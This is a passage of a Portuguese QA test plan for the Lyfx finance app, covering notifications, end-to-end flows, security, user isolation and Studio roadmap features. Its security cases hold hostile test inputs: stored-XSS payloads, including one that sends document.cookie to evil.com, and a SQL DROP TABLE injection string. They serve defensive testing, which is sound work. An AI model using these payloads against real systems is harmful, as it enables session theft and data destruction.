**Resultado esperado:** Notificação criada com `fingerprint: "goal-{paymentId}"`, link `/goals`.

---

### NOT-13 — syncDangerAlerts: despesa sazonal em ≤ 1 mês
**Prioridade:** ALTO
**Pré-condições:** Transaction yearly com próximo vencimento em < 30 dias
**Resultado esperado:** Notificação criada com `fingerprint: "seasonal-{txId}"`, link `/fixed-expenses`.

---

### NOT-14 — syncDangerAlerts: passivo crítico (cheque especial/rotativo ativo)
**Prioridade:** ALTO
**Pré-condições:** Liability tipo `cheque_especial` ou `rotativo` com `currentBalance > 0`, `status: active`
**Resultado esperado:** Notificação criada com `fingerprint: "liability-{id}"`, link `/liabilities`.

---

### NOT-15 — Fingerprint expirado permite re-criação
**Prioridade:** MÉDIO
**Pré-condições:** Notificação com fingerprint criada há 8+ dias (expiresAt < now)
**Resultado esperado:** `syncDangerAlerts` não a encontra na busca `{ expiresAt: { gt: now } }`. Nova notificação criada com novo TTL de 7d.

---

### NOT-16 — Alertas automáticos não exibem botão de excluir
**Prioridade:** CRÍTICO
**Pré-condições:** Notificação com `fingerprint != null` no dropdown do sino
**Resultado esperado:** UI não exibe botão de excluir para essas notificações. Apenas as de `fingerprint: null` têm botão de dismiss.

---

### NOT-17 — Expiração de notificação (expiresAt no passado)
**Prioridade:** MÉDIO
**Pré-condições:** Notificação com `expiresAt = ontem`
**Resultado esperado:** `getNotifications` não retorna essa notificação (filtro `OR: [{ expiresAt: null }, { expiresAt: { gt: now } }]`). Badge não a conta.

---

### 20.3 Segurança e Isolamento

### NOT-18 — IDOR: excluir notificação de outro usuário
**Prioridade:** CRÍTICO
**Passos:** Logar como Usuário B; chamar `deleteNotification(idDeNotificacaoDeA)`
**Resultado esperado:** `WHERE { id, userId, fingerprint: null }` — userId do Usuário B não bate com a notificação de A. Operação sem efeito. Notificação de A preservada.

---

### NOT-19 — markAsRead sem sessão
**Prioridade:** CRÍTICO
**Resultado esperado:** `requireAuth()` lança `Error("Unauthenticated")`. Nenhuma notificação alterada.

---

### 20.4 Critérios de Aceite — Notificações

- [ ] Badge conta apenas notificações com `fingerprint: null` e `readAt: null`
- [ ] deleteNotification respeita filtro `fingerprint: null` (nunca apaga alertas automáticos)
- [ ] deleteAllNotifications respeita filtro `fingerprint: null`
- [ ] syncDangerAlerts é idempotente (fingerprint previne duplicatas)
- [ ] Notificações expiradas não aparecem no dropdown
- [ ] Notificação de boas-vindas enviada ao criar usuário via Studio
- [ ] Broadcast do Studio chega ao sino do usuário destinatário
- [ ] Broadcast para plano atinge apenas usuários do plano

---

## 21. Fluxos Transversais End-to-End

### FT-A — Transação e seus efeitos em cascata
**Prioridade:** CRÍTICO
**Passos:** Criar transação "Despesa variável" R$ 750; verificar `/dashboard`, `/budget`, `/alerts`, `/health`
**Resultado esperado:** Todos os módulos refletem a nova transação sem ação adicional. DRE atualiza, barra de orçamento vai para âmbar, alerta de aviso ativo, score de saúde afetado.

---

### FT-B — Parcelamento ponta a ponta
**Prioridade:** ALTO
**Passos:** Criar parcelamento `Geladeira` R$ 3.000 em 3x; verificar meses +0, +1, +2 em `/transactions` e `/projections`
**Resultado esperado:** Parcelas distribuídas corretamente em todas as visualizações.

---

### FT-C — Meta: criação → pagamento → conclusão → widget
**Prioridade:** ALTO
**Resultado esperado:** Meta "Concluída" após marcar todas as cobranças. Widget no dashboard reflete progresso em tempo real.

---

### FT-D — Passivo → Modo Recuperação → Banner em Metas
**Prioridade:** ALTO
**Resultado esperado:** Passivo de 7% a.m. → banner em Metas; Modo Recuperação ordena por taxa.

---

### FT-E — Score de saúde: modificação → impacto por dimensão
**Prioridade:** CRÍTICO
**Resultado esperado:** Passivo de alto valor → Comprometimento reduz. Transação debit_longterm → Poupança aumenta.

---

### FT-F — Despesa anual: criação → projeção → alerta sazonal
**Prioridade:** ALTO
**Resultado esperado:** IPTU anual aparece em `/fixed-expenses`, no gráfico de projeção como pico, na provisão sazonal e em `/alerts`.

---

### FT-G — Instituição → Passivo → Transação → Exclusão em cascade
**Prioridade:** ALTO
**Resultado esperado:** Excluir instituição preserva passivos e transações com FKs limpas (null).

---

### FT-H — Score muda → trilha educacional muda
**Prioridade:** ALTO
**Resultado esperado:** Mudar score de 60–79 para <40 atualiza trilha recomendada de "stable" para "critical" ou "serious".

---

### FT-I — Reembolso Especial → Transaction → Dashboard
**Prioridade:** CRÍTICO
**Passos:** Criar período KM; adicionar trajetos e notas; submeter; verificar Transaction em `/transactions` e KPI de receita no `/dashboard`
**Resultado esperado:** Transaction `credit_variable` com data D+5 aparece no DRE do mês correspondente. KPI Receita do Dashboard atualizado.

---

### FT-J — Reabrir período KM → Transaction deletada → Dashboard atualiza
**Prioridade:** CRÍTICO
**Passos:** Submeter período; verificar Transaction em `/transactions`; reabrir período; verificar novamente
**Resultado esperado:** Após reabrir, Transaction **não aparece mais** em `/transactions`. Dashboard exclui o valor do KPI de Receita.

---

### FT-K — Broadcast Studio → sino do usuário
**Prioridade:** ALTO
**Passos:** No Studio, enviar notificação para usuário X; logar como X; verificar sino
**Resultado esperado:** Badge aparece. Notificação visível no dropdown com título e corpo enviados.

---

### FT-L — Notificação de boas-vindas → novo usuário
**Prioridade:** ALTO
**Passos:** Criar usuário via Studio; logar com o novo usuário; verificar sino
**Resultado esperado:** Badge "1" no sino. Notificação "Bem-vindo ao Lyfx!" visível.

---

## 22. Segurança

### SEC-01 — IDOR: acesso a transação de outro usuário
**Prioridade:** CRÍTICO
**Resultado esperado:** Server Action retorna erro de autorização. Dados do Usuário A não retornados ou modificados.

---

### SEC-02 — IDOR: excluir meta de outro usuário
**Prioridade:** CRÍTICO
**Resultado esperado:** Operação negada. Meta do Usuário A não excluída.

---

### SEC-03 — IDOR: editar passivo de outro usuário
**Prioridade:** CRÍTICO
**Resultado esperado:** Operação negada. Passivo do Usuário A não alterado.

---

### SEC-04 — IDOR: acessar bens de outro usuário
**Prioridade:** CRÍTICO
**Resultado esperado:** Dados do Usuário A não retornados.

---

### SEC-05 — IDOR: acessar período KM de outro usuário
**Prioridade:** CRÍTICO
**Passos:** Logar como Usuário B; chamar `getKmPeriod(idDoUsarioA)`
**Resultado esperado:** Retorna `null`. Filtro `WHERE { id, userId }` isola o acesso.

---

### SEC-06 — IDOR: deletar lugar salvo KM de outro usuário
**Prioridade:** CRÍTICO
**Resultado esperado:** `db.kmPlace.deleteMany({ where: { id, userId } })` — não afeta registros de outro usuário.

---

### SEC-07 — XSS stored em descrição de transação
**Prioridade:** CRÍTICO
**Passos:** Descrição: `<script>alert('XSS')</script>`
**Resultado esperado:** Texto exibido literalmente em `/transactions`, `/dashboard` e DRE. Nenhum alerta executado.

---

### SEC-08 — XSS stored em nome de tag
**Prioridade:** CRÍTICO
**Passos:** Nome: `<img src=x onerror=alert(1)>`
**Resultado esperado:** Texto literal exibido. Nenhum código executado.

---

### SEC-09 — XSS stored em nome de período KM
**Prioridade:** ALTO
**Passos:** Nome do período: `<script>fetch('https://evil.com?c='+document.cookie)</script>`
**Resultado esperado:** Nome exibido como texto literal em todos os contextos. Nenhuma requisição externa realizada.

---

### SEC-10 — XSS stored em nota de passivo
**Prioridade:** ALTO
**Resultado esperado:** Notas exibidas como texto literal. Nenhuma requisição para domínio externo.

---

### SEC-11 — Input com SQL metacharacters
**Prioridade:** ALTO
**Passos:** Descrição: `'; DROP TABLE "Transaction"; --`
**Resultado esperado:** Texto salvo literalmente. Banco intacto. Prisma usa parameterized queries.

---

### SEC-12 — Payload de 10.000 caracteres
**Prioridade:** MÉDIO
**Resultado esperado:** Sistema bloqueia com validação OU aceita sem crash/timeout/corrupção.

---

### SEC-13 — Caracteres Unicode e emojis
**Prioridade:** MÉDIO
**Passos:** Descrição: `Café ☕ — João 中文 العربية 🎉`
**Resultado esperado:** Texto exibido exatamente como digitado.

---

### SEC-14 — Acessar rota protegida com cookie forjado
**Prioridade:** CRÍTICO
**Passos:** Criar manualmente cookie `lyfx_session = "cuid123.invalidsig"`; acessar `/dashboard`
**Resultado esperado:** HMAC inválido → `decode()` retorna null → `requireAuth()` redireciona para `/login`.

---

### SEC-15 — Chamar Server Action sem cookie de sessão
**Prioridade:** CRÍTICO
**Resultado esperado:** `requireAuth()` lança `Error("Unauthenticated")`. Dados não retornados.

---

### SEC-16 — Cookie `lyfx_admin` só válido em `/studio` (path-scoped)
**Prioridade:** CRÍTICO
**Passos:** Logar no Studio; verificar que cookie `lyfx_admin` tem `path: /studio`; tentar usar em rota fora de `/studio`
**Resultado esperado:** Cookie não enviado pelo browser para rotas fora de `/studio`. Acesso ao Studio sem o cookie correto resulta em formulário de senha.

---

### SEC-17 — Cookie `lyfx_session` com httpOnly
**Prioridade:** CRÍTICO
**Passos:** Via DevTools console, tentar acessar `document.cookie`
**Resultado esperado:** Cookie `lyfx_session` não visível via JavaScript. `httpOnly: true` impede acesso por JS.

---

### SEC-18 — Acessar rota com cookie de sessão de usuário deletado
**Prioridade:** ALTO
**Passos:** Logar como Usuário A; deletar Usuário A no Studio; tentar acessar `/dashboard` com cookie ainda ativo
**Resultado esperado:** Redirecionamento para limpar sessão e depois para `/login`. Sem loop infinito.

---

### SEC-19 — Proxy middleware: rota protegida sem sessão redireciona para /login [CS-31]
**Prioridade:** CRÍTICO
**Passos:** Apagar o cookie `lyfx_session` via DevTools; acessar `/dashboard` diretamente pela URL
**Resultado esperado:** Middleware intercepta antes da renderização; redirect imediato para `/login?redirect=/dashboard`. Nenhum conteúdo do dashboard é servido.

---

### SEC-20 — Proxy middleware: redirect preserva rota original [CS-31]
**Prioridade:** ALTO
**Passos:** Sem sessão, acessar `/transactions`; fazer login; verificar destino após autenticação
**Resultado esperado:** Após login bem-sucedido, usuário é redirecionado para `/transactions` (não para `/dashboard`).

---

### SEC-21 — Proxy middleware: cookie com HMAC inválido é rejeitado na borda [CS-31]
**Prioridade:** CRÍTICO
**Passos:** Via DevTools, editar o cookie `lyfx_session` corrompendo os últimos 4 caracteres do HMAC; recarregar `/dashboard`
**Resultado esperado:** Middleware rejeita o cookie (validação HMAC via Web Crypto); redirect para `/login`. Não passa pela renderização do layout.

---

### SEC-22 — Proxy middleware: usuário autenticado acessando /login é redirecionado [CS-31]
**Prioridade:** MÉDIO
**Passos:** Com sessão válida, navegar para `/login`
**Resultado esperado:** Middleware detecta sessão válida; redirect automático para `/dashboard`. Tela de login não é exibida.

---

### SEC-23 — Headers HTTP de segurança presentes em todas as respostas [CS-31]
**Prioridade:** ALTO
**Passos:** Abrir DevTools → Network; carregar qualquer página do sistema; inspecionar Response Headers
**Resultado esperado:** Presença obrigatória de: `x-frame-options: DENY`, `x-content-type-options: nosniff`, `referrer-policy: strict-origin-when-cross-origin`, `permissions-policy: camera=(), microphone=(), geolocation=(self), payment=()`, `x-xss-protection: 1; mode=block`

---

### SEC-24 — X-Frame-Options impede clickjacking [CS-31]
**Prioridade:** ALTO
**Passos:** Criar HTML local com `<iframe src="http://localhost:3000/dashboard">`; abrir no browser
**Resultado esperado:** Browser recusa carregar o Lyfx no iframe (`x-frame-options: DENY`). Console exibe erro de framing.

---

### SEC-25 — Página 404 customizada exibe identidade visual Lyfx [CS-31]
**Prioridade:** BAIXO
**Passos:** Acessar qualquer rota inexistente, ex: `/rota-que-nao-existe`
**Resultado esperado:** Página exibe expressão matemática `f(404) = ∄` em Playfair Display com cyan; botões "Voltar ao Dashboard" e "Início" funcionais. Não exibe a página padrão do Next.js.

---

### SEC-26 — Rate limiting: CAPTCHA exibido após threshold de falhas [CS-32]
**Prioridade:** CRÍTICO
**Pré-condição:** Studio → Painel → Rate Limiting: definir captchaThreshold=2, blockThreshold=5, window=30
**Passos:** Na tela de login, submeter credenciais inválidas 2 vezes
**Resultado esperado:** Na 3ª tentativa, widget Cloudflare Turnstile aparece abaixo dos campos antes de permitir submissão. Sem o widget resolvido, botão não submete.

---

### SEC-27 — Rate limiting: IP bloqueado após threshold de bloqueio [CS-32]
**Prioridade:** CRÍTICO
**Pré-condição:** captchaThreshold=2, blockThreshold=5 (mesma config do SEC-26)
**Passos:** Submeter credenciais inválidas 5 vezes (passando pelo CAPTCHA quando necessário)
**Resultado esperado:** Banner vermelho "Acesso temporariamente bloqueado. Tente novamente em X min." aparece. Botão "Entrar" fica desabilitado. Não é possível submeter o formulário.

---

### SEC-28 — Rate limiting: desbloqueio automático por janela deslizante [CS-32]
**Prioridade:** ALTO
**Pré-condição:** IP bloqueado conforme SEC-27; window=1 (1 minuto para teste rápido)
**Passos:** Aguardar 1 minuto e recarregar a página de login
**Resultado esperado:** Banner de bloqueio desaparece; formulário de login volta ao estado normal, permitindo nova tentativa.

---

### SEC-29 — Rate limiting: thresholds configuráveis via Studio [CS-32]
**Prioridade:** MÉDIO
**Passos:** Studio → Painel → Segurança — Rate Limiting; alterar "Tentativas antes do CAPTCHA" para 3; clicar Salvar; tentar login com credenciais inválidas 3 vezes
**Resultado esperado:** CAPTCHA aparece na 4ª tentativa (não na 11ª). Valor salvo persiste após reload do Studio.

---

### SEC-30 — Política de senha: criação de conta rejeita senha fraca [CS-33]
**Prioridade:** CRÍTICO
**Passos:** Em `/login` → modo "Criar conta"; preencher nome e e-mail; digitar senha `senha123` (sem maiúscula e sem especial); clicar "Criar conta"
**Resultado esperado:** Erro exibido descrevendo o requisito faltante. Conta não é criada.

---

### SEC-31 — Política de senha: barra de força exibe nível em tempo real [CS-33]
**Prioridade:** ALTO
**Passos:** Em `/login` → modo "Criar conta"; digitar progressivamente no campo Senha: (1) `a` (2) `aBc` (3) `aBc1` (4) `aBc1@xyz`
**Resultado esperado:** (1) barra vermelha "Fraca"; (2) âmbar "Razoável"; (3) cyan-dim "Boa"; (4) cyan "Forte" + badge verde "Todos os requisitos atendidos"

---

### SEC-32 — Política de senha: indicador de match no campo confirmar [CS-33]
**Prioridade:** ALTO
**Passos:** No formulário de criação, preencher Senha com `Abc1@xyz`; digitar `Abc1@xy` no campo Confirmar (1 char a menos)
**Resultado esperado:** Badge vermelho "As senhas não coincidem" visível. Ao completar `Abc1@xyz` no confirmar: badge muda para verde "As senhas coincidem".

---

### SEC-33 — Política de senha: troca de senha no perfil aplica mesmas regras [CS-33]
**Prioridade:** ALTO
**Passos:** Navegar para `/profile` → seção "Alterar senha"; preencher senha atual correta; digitar `novasenha` em "Nova senha" (sem maiúscula/número/especial); clicar "Alterar senha"
**Resultado esperado:** Erro descrevendo o requisito faltante. Senha não é alterada. Barra de força exibe nível "Razoável" ou inferior.

---

### SEC-34 — Sessões: lista de sessões ativas exibida no perfil [CS-34]
**Prioridade:** ALTO
**Pré-condições:** Usuário logado; pelo menos 1 sessão ativa
**Passos:** Navegar para `/profile` → seção "Sessões Ativas"
**Resultado esperado:** Ao menos uma sessão listada com IP, informação de dispositivo e tempo relativo. Sessão atual marcada com badge "Esta sessão".

---

### SEC-35 — Sessões: revogar sessão individual [CS-34]
**Prioridade:** CRÍTICO
**Pré-condições:** Duas sessões ativas (abrir em dois navegadores diferentes)
**Passos:** No perfil do navegador A, clicar "Revogar" na sessão do navegador B
**Resultado esperado:** Sessão do navegador B é invalidada. Ao recarregar a página no navegador B, ocorre redirecionamento para `/login`. Sessão do navegador A permanece ativa.

---

### SEC-36 — Sessões: revogar todas as outras sessões [CS-34]
**Prioridade:** CRÍTICO
**Pré-condições:** Três ou mais sessões ativas (abrir em múltiplos navegadores)
**Passos:** No perfil do navegador A, clicar "Sair de todos os outros dispositivos"
**Resultado esperado:** Apenas a sessão do navegador A permanece ativa. Os demais navegadores redirecionam para `/login` ao recarregar. Sessão do navegador A não é afetada.

---

### SEC-37 — Sessões: troca de senha revoga outras sessões [CS-34]
**Prioridade:** CRÍTICO
**Pré-condições:** Usuário logado em dois navegadores (A e B)
**Passos:** No navegador A, trocar a senha com sucesso
**Resultado esperado:** Navegador A permanece logado (sessão atual preservada). Navegador B é redirecionado para `/login` ao recarregar.

---

### SEC-38 — Audit Log: evento de login registrado [CS-35]
**Prioridade:** ALTO
**Passos:** Fazer logout e login novamente; navegar para `/profile` → seção "Histórico de Segurança"
**Resultado esperado:** Evento "Login realizado" com variante success (ícone verde) aparece no topo da lista, com IP e tempo relativo.

---

### SEC-39 — Audit Log: evento de troca de senha registrado [CS-35]
**Prioridade:** ALTO
**Passos:** Trocar senha com sucesso; navegar para `/profile` → "Histórico de Segurança"
**Resultado esperado:** Evento "Senha alterada" com variante warning (ícone âmbar) aparece no histórico com timestamp recente.

---

### SEC-40 — Audit Log: histórico no Studio mostra eventos de todos os usuários [CS-35]
**Prioridade:** ALTO
**Pré-condições:** Dois usuários cadastrados, ambos com atividade recente
**Passos:** Acessar Studio → aba "Segurança"
**Resultado esperado:** Lista exibe eventos de múltiplos usuários. Coluna exibe nome e e-mail do usuário de cada evento.

---

### SEC-41 — Audit Log: filtros no Studio funcionam corretamente [CS-35]
**Prioridade:** MÉDIO
**Passos:** Studio → aba "Segurança"; selecionar um usuário específico no filtro; verificar lista
**Resultado esperado:** Lista exibe apenas eventos do usuário selecionado. Ao selecionar "Todos", todos os eventos voltam a aparecer. Filtro por tipo de evento reduz a lista ao tipo escolhido.

---

### SEC-42 — OAuth: botões desabilitados sem credenciais no ambiente [CS-36]
**Prioridade:** MÉDIO
**Pré-condições:** Remover GOOGLE_CLIENT_ID do `.env` (ou testar com credenciais ausentes)
**Passos:** Acessar `/login`
**Resultado esperado:** Botão "Entrar com Google" exibido com opacidade reduzida, sem link e não clicável. Botão "Entrar com Microsoft" segue comportamento conforme suas credenciais.

---

### SEC-43 — OAuth Google: fluxo completo de login [CS-36]
**Prioridade:** CRÍTICO
**Pré-condições:** `GOOGLE_CLIENT_ID` e `GOOGLE_CLIENT_SECRET` configurados no `.env`; `APP_URL=http://localhost:3000`
**Passos:** Clicar "Entrar com Google" → autorizar no Google → aguardar callback
**Resultado esperado:** Redirecionamento para `/dashboard` após autorização. Nenhum parâmetro de erro na URL. Sessão ativa no perfil mostra nova entrada.

---

### SEC-44 — OAuth: erro de autenticação exibido via flash cookie (URL limpa) [CS-36]
**Prioridade:** ALTO
**Passos:** Simular erro de OAuth (ex: manipular o `state` cookie manualmente); aguardar callback
**Resultado esperado:** Redirecionamento para `/login` com mensagem de erro em português (ex: "Link expirado ou inválido. Tente novamente."). URL é `/login` — sem parâmetros `?error=...`. Após reload, mensagem desaparece.

---

### SEC-45 — OAuth: conta social vinculada a usuário existente por e-mail [CS-36]
**Prioridade:** CRÍTICO
**Pré-condições:** Usuário cadastrado com e-mail `teste@gmail.com` via formulário normal
**Passos:** Fazer logout; clicar "Entrar com Google"; autenticar com a conta `teste@gmail.com` no Google
**Resultado esperado:** Usuário é logado na conta existente (sem criar duplicata). Conta Google fica vinculada ao usuário. Sessão ativa é criada normalmente.

### SEC-46 — 2FA: setup completo — QR Code → verificação → backup codes [CS-37a]
**Prioridade:** CRÍTICO
**Passos:** Perfil → Segurança → Ativar 2FA → escanear QR Code com Google Authenticator → digitar código de 6 dígitos → confirmar
**Resultado esperado:** 2FA ativado. 8 backup codes exibidos uma única vez. Status badge muda para verde com "8 códigos de backup restantes". Evento `auth.2fa.enabled` no histórico de segurança.

### SEC-47 — 2FA: login com código TOTP correto [CS-37a]
**Prioridade:** CRÍTICO
**Pré-condições:** 2FA ativado na conta
**Passos:** Fazer logout → entrar com e-mail + senha → digitar código atual do autenticador
**Resultado esperado:** Login concluído. Sessão criada. Redirect para /dashboard.

### SEC-48 — 2FA: código TOTP inválido é rejeitado [CS-37a]
**Prioridade:** CRÍTICO
**Pré-condições:** 2FA ativado
**Passos:** Na etapa 2FA do login, digitar código errado (ex: 000000)
**Resultado esperado:** Mensagem "Código inválido. Verifique o horário do seu dispositivo." Sem sessão criada. Evento `auth.2fa.failed` no audit log.

### SEC-49 — 2FA: cookie pendente expira após 5 minutos [CS-37a]
**Prioridade:** ALTO
**Passos:** Fazer login (senha ok) → aguardar 5+ minutos na tela de TOTP → submeter código válido
**Resultado esperado:** Mensagem "Sessão expirada. Faça login novamente." Cookie `lyfx_2fa` inválido rejeitado.

### SEC-50 — 2FA: login com código de backup [CS-37a]
**Prioridade:** CRÍTICO
**Pré-condições:** 2FA ativado; backup codes gerados
**Passos:** Na etapa 2FA, clicar "Usar código de backup" → inserir um dos 8 códigos no formato XXXX-XXXX-XXXX
**Resultado esperado:** Login concluído. Código consumido (não pode ser usado novamente). Contagem de backups reduz em 1. Evento `auth.2fa.backup_used` com `remaining` no audit log.

### SEC-51 — 2FA: código de backup já usado é rejeitado [CS-37a]
**Prioridade:** ALTO
**Passos:** Usar o mesmo backup code duas vezes
**Resultado esperado:** Segunda tentativa retorna erro "Código de backup inválido."

### SEC-52 — 2FA: desativar 2FA exige código TOTP [CS-37a]
**Prioridade:** CRÍTICO
**Passos:** Perfil → Segurança → Desativar → digitar código atual do autenticador → confirmar
**Resultado esperado:** 2FA desativado. Badge muda para cinza. Evento `auth.2fa.disabled` no audit log. Próximo login não exige TOTP.

### SEC-53 — 2FA: desativação com código errado é bloqueada [CS-37a]
**Prioridade:** ALTO
**Passos:** No modal de desativação, digitar código errado
**Resultado esperado:** Mensagem "Código inválido." 2FA permanece ativo.

### SEC-54 — 2FA: regenerar códigos de backup [CS-37a]
**Prioridade:** ALTO
**Passos:** Perfil → Segurança → Regenerar códigos → confirmar com TOTP → novos 8 códigos exibidos
**Resultado esperado:** 8 novos códigos gerados. Códigos anteriores invalidados. Contagem volta para 8.

### SEC-55 — Kanban: drag-and-drop move card entre colunas [CS-20]
**Prioridade:** MÉDIO
**Passos:** Studio → Roadmap → arrastar card do Backlog para Em andamento
**Resultado esperado:** Card aparece na nova coluna. Mudança persiste em `docs/cs-board.json` após 800ms (debounce).

### SEC-56 — Kanban: modal de detalhes salva todas as informações [CS-20]
**Prioridade:** MÉDIO
**Passos:** Clicar em qualquer card → editar título, descrição, versão, commit hash → Ctrl+S ou fechar
**Resultado esperado:** Dados salvos em `cs-board.json`. Ao reabrir o modal, campos mostram os valores atualizados.

### SEC-57 — Kanban: ordenação por coluna funciona em Concluídas [CS-20]
**Prioridade:** BAIXO
**Passos:** Studio → Roadmap → coluna Concluídas → clicar ícone de ordenação (asc/desc)
**Resultado esperado:** Cards ordenados por `completedAt`. Tiebreaker por `order` quando datas são iguais. CS mais recente aparece no topo no modo desc.

---

## 23. Isolamento Multi-Usuário

### ISO-01 — Transações isoladas entre usuários
**Prioridade:** CRÍTICO
**Resultado esperado:** Usuário B vê zero transações do Usuário A.

---

### ISO-02 — Tags isoladas entre usuários
**Prioridade:** ALTO
**Resultado esperado:** Lista de tags de B está vazia quando A tem tags.

---

### ISO-03 — Passivos isolados entre usuários
**Prioridade:** ALTO
**Resultado esperado:** Nenhum passivo do Usuário A visível para B.

---

### ISO-04 — Bens isolados entre usuários
**Prioridade:** ALTO
**Resultado esperado:** Nenhum bem do Usuário A visível para B.

---

### ISO-05 — Score de saúde não usa dados de outro usuário
**Prioridade:** CRÍTICO
**Resultado esperado:** Score do Usuário B calculado apenas com seus próprios dados (provavelmente 0 para novo usuário).

---

### ISO-06 — PillProgress isolado entre usuários
**Prioridade:** ALTO
**Resultado esperado:** Nenhuma pílula aparece como concluída para B. Streak = 0.

---

### ISO-07 — Reembolsos isolados entre usuários
**Prioridade:** MÉDIO
**Resultado esperado:** Lista vazia para B. Nenhum reembolso do Usuário A visível.

---

### ISO-08 — Períodos KM isolados entre usuários
**Prioridade:** CRÍTICO
**Pré-condições:** Usuário A com 3 períodos KM submetidos
**Passos:** Logar como Usuário B; verificar `/km-reimbursement`
**Resultado esperado:** Zero períodos visíveis. `getKmPeriods` filtra `WHERE { userId }`.

---

### ISO-09 — Lugares salvos KM isolados entre usuários
**Prioridade:** ALTO
**Resultado esperado:** Usuário B não vê os lugares salvos do Usuário A.

---

### ISO-10 — Notificações isoladas entre usuários
**Prioridade:** CRÍTICO
**Pré-condições:** Usuário A com 5 notificações
**Passos:** Logar como Usuário B; verificar sino
**Resultado esperado:** Badge = 0. Dropdown vazio (sem notificações do Usuário A).

---

### ISO-11 — KmConfig isolado por usuário
**Prioridade:** ALTO
**Resultado esperado:** Alteração de `gasolineRate` pelo Usuário A não afeta configuração do Usuário B.

---

## 24. Componentes Transversais

### CT-01 — MonthPicker: abrir, navegar e selecionar
**Prioridade:** MÉDIO
**Resultado esperado:** Dropdown abre. Navegação de anos funciona. Seleção fecha o dropdown. Mês atual destacado em cyan.

---

### CT-02 — MonthPicker: limpar seleção
**Prioridade:** BAIXO
**Resultado esperado:** Seleção limpa ao clicar em ×. MonthPicker volta ao estado sem seleção.

---

### CT-03 — CountrySelect: filtrar e selecionar
**Prioridade:** MÉDIO
**Passos:** Digitar `bra` no campo; verificar "Brasil" no topo; selecionar
**Resultado esperado:** Brasil selecionado. Países lusófonos aparecem no topo antes de filtrar.

---

### CT-04 — CountrySelect: limpar seleção
**Prioridade:** BAIXO
**Resultado esperado:** Campo volta ao estado vazio ao clicar em ×.

---

### CT-05 — UserMenu fecha ao clicar fora
**Prioridade:** MÉDIO
**Resultado esperado:** Dropdown fecha. Nenhuma navegação ocorre.

---

### CT-06 — Banner de manutenção global
**Prioridade:** ALTO
**Pré-condições:** Modo manutenção ativado no Studio
**Resultado esperado:** Banner amarelo aparece no topo de `/dashboard`, `/transactions`, `/goals` e demais rotas do app. Não aparece em `/studio`.

---

### CT-07 — ActionBar fecha ao clicar em outra transação
**Prioridade:** BAIXO
**Pré-condições:** ActionBar aberta para Transação A
**Passos:** Clicar em Transação B
**Resultado esperado:** ActionBar fecha e reabre para a Transação B. Não fica duas ActionBars abertas.

---

### CT-08 — Modais fecham ao clicar fora (overlay)
**Prioridade:** BAIXO
**Resultado esperado:** Clicar no overlay escuro fora do modal o fecha sem salvar o formulário.

---

---

## 24.1 Studio — Kanban v2 (CS-59)

### KB-01 — Migração v1→v2 do board
**Prioridade:** ALTO
**Passos:** Abrir o Studio → aba Roadmap com um `docs/cs-board.json` no schema v1 (sem `checklist`/`comments`/`startedAt`/`dueAt`).
**Resultado esperado:** Board abre sem erro; ao salvar qualquer alteração, o arquivo passa a `version: 2` com todos os cards ganhando os campos v2 vazios. Nenhum dado v1 (título, versão, completedAt, labels) é perdido. Reabrir mantém tudo.

### KB-02 — Checklist com barra de progresso
**Prioridade:** MÉDIO
**Passos:** Abrir um card → adicionar subtarefas → marcar/desmarcar itens.
**Resultado esperado:** Barra de progresso reflete feitos/total; card fechado mostra chip `feito/total` (verde quando 100%). Remover item recalcula.

### KB-03 — Datas de início/prazo e chip de vencimento
**Prioridade:** MÉDIO
**Passos:** Definir `Prazo` para hoje, para +2 dias e para uma data passada.
**Resultado esperado:** Chip no card: vermelho para atrasada/hoje, âmbar para ≤ 3 dias, neutro para futuro distante. Card em Concluídas não exibe chip de prazo.

### KB-04 — Comentários e log de atividade automático
**Prioridade:** ALTO
**Passos:** Escrever um comentário e pressionar Enter; depois arrastar o card para outra coluna.
**Resultado esperado:** Comentário renderiza com timestamp, input limpa, persiste imediatamente (sem clicar Salvar). Mover entre colunas gera entrada automática de atividade ("Movida de X para Y"). Card fechado mostra chip com a contagem de comentários.

### KB-05 — Início automático ao entrar em "Em andamento"
**Prioridade:** BAIXO
**Passos:** Arrastar um card sem `startedAt` do Backlog para Em andamento.
**Resultado esperado:** `startedAt` é preenchido automaticamente com a data atual.

### KB-06 — Agrupamento por release em Concluídas
**Prioridade:** MÉDIO
**Passos:** Observar a coluna Concluídas com cards de várias versões.
**Resultado esperado:** Cards agrupados em seções colapsáveis por versão, mais nova primeiro; cards sem versão em "Sem release"; a release mais nova vem expandida por padrão. Toda versão exibida corresponde a uma tag git existente (nenhuma versão fantasma).

### KB-07 — Filtro por label
**Prioridade:** MÉDIO
**Passos:** Clicar em um ou mais chips de label no header do board; depois "limpar filtro".
**Resultado esperado:** Board mostra apenas cards que têm pelo menos uma das labels ativas (OR); limpar restaura todos.

### KB-08 — Modo assistido (somente leitura) — CS-72
**Prioridade:** ALTO
**Passos:** Com o modo assistido ativo, tentar arrastar um card, abrir um card e editá-lo, e localizar o botão de adicionar. Depois desativar o modo.
**Resultado esperado:** Com o modo ativo: cards não arrastam, o modal abre com todos os campos desabilitados e não há botão de adicionar em nenhuma coluna. Desativar exige confirmação explícita (alerta de que as mudanças podem divergir do fluxo automatizado); ativar não pede confirmação. A escolha sobrevive ao reload.

---

## 24.2 Studio — Roadmap de fonte dupla (CS-76)

### RM-01 — Origem dos cards e a fronteira de edição
**Prioridade:** CRÍTICO
**Passos:** Com o modo assistido desligado, observar as etiquetas de origem em cada coluna. Tentar arrastar um card de Concluídas ou de Revisão; abrir um deles.
**Resultado esperado:** Backlog/Bloqueado/Em andamento exibem etiqueta azul `local`; Revisão e Concluídas exibem etiqueta verde `github`. Cards verdes não arrastam (`draggable=false`) e abrem em modo leitura, **mesmo com o modo assistido desligado**. Botão de adicionar existe apenas nas três colunas locais.

### RM-02 — Persistência do planejamento no banco
**Prioridade:** CRÍTICO
**Passos:** Criar um card no Backlog informando número CS e título. Recarregar a página. Editar o card, recarregar de novo. Excluí-lo.
**Resultado esperado:** O card persiste entre reloads (está no PostgreSQL, não no arquivo do repositório). Nenhuma alteração no `docs/cs-board.json` — `git status` permanece limpo. A criação sem número CS é recusada, e um CS duplicado também.

### RM-03 — Trava aplicada no servidor
**Prioridade:** CRÍTICO
**Passos:** Simular uma aba desatualizada: abrir o roadmap em duas abas, mergear (ou fechar) a PR de um card que está em Revisão e, na aba antiga — que ainda mostra o card como editável — provocar um salvamento.
**Resultado esperado:** O servidor **recusa** a gravação inteira e a tela exibe o aviso "Estes cards pertencem ao Git e não podem ser editados aqui: CS-NN", com ação de recarregar. Nada é gravado parcialmente. Após recarregar, o card aparece em Concluídas.

### RM-04 — Coluna Revisão projetada das PRs abertas
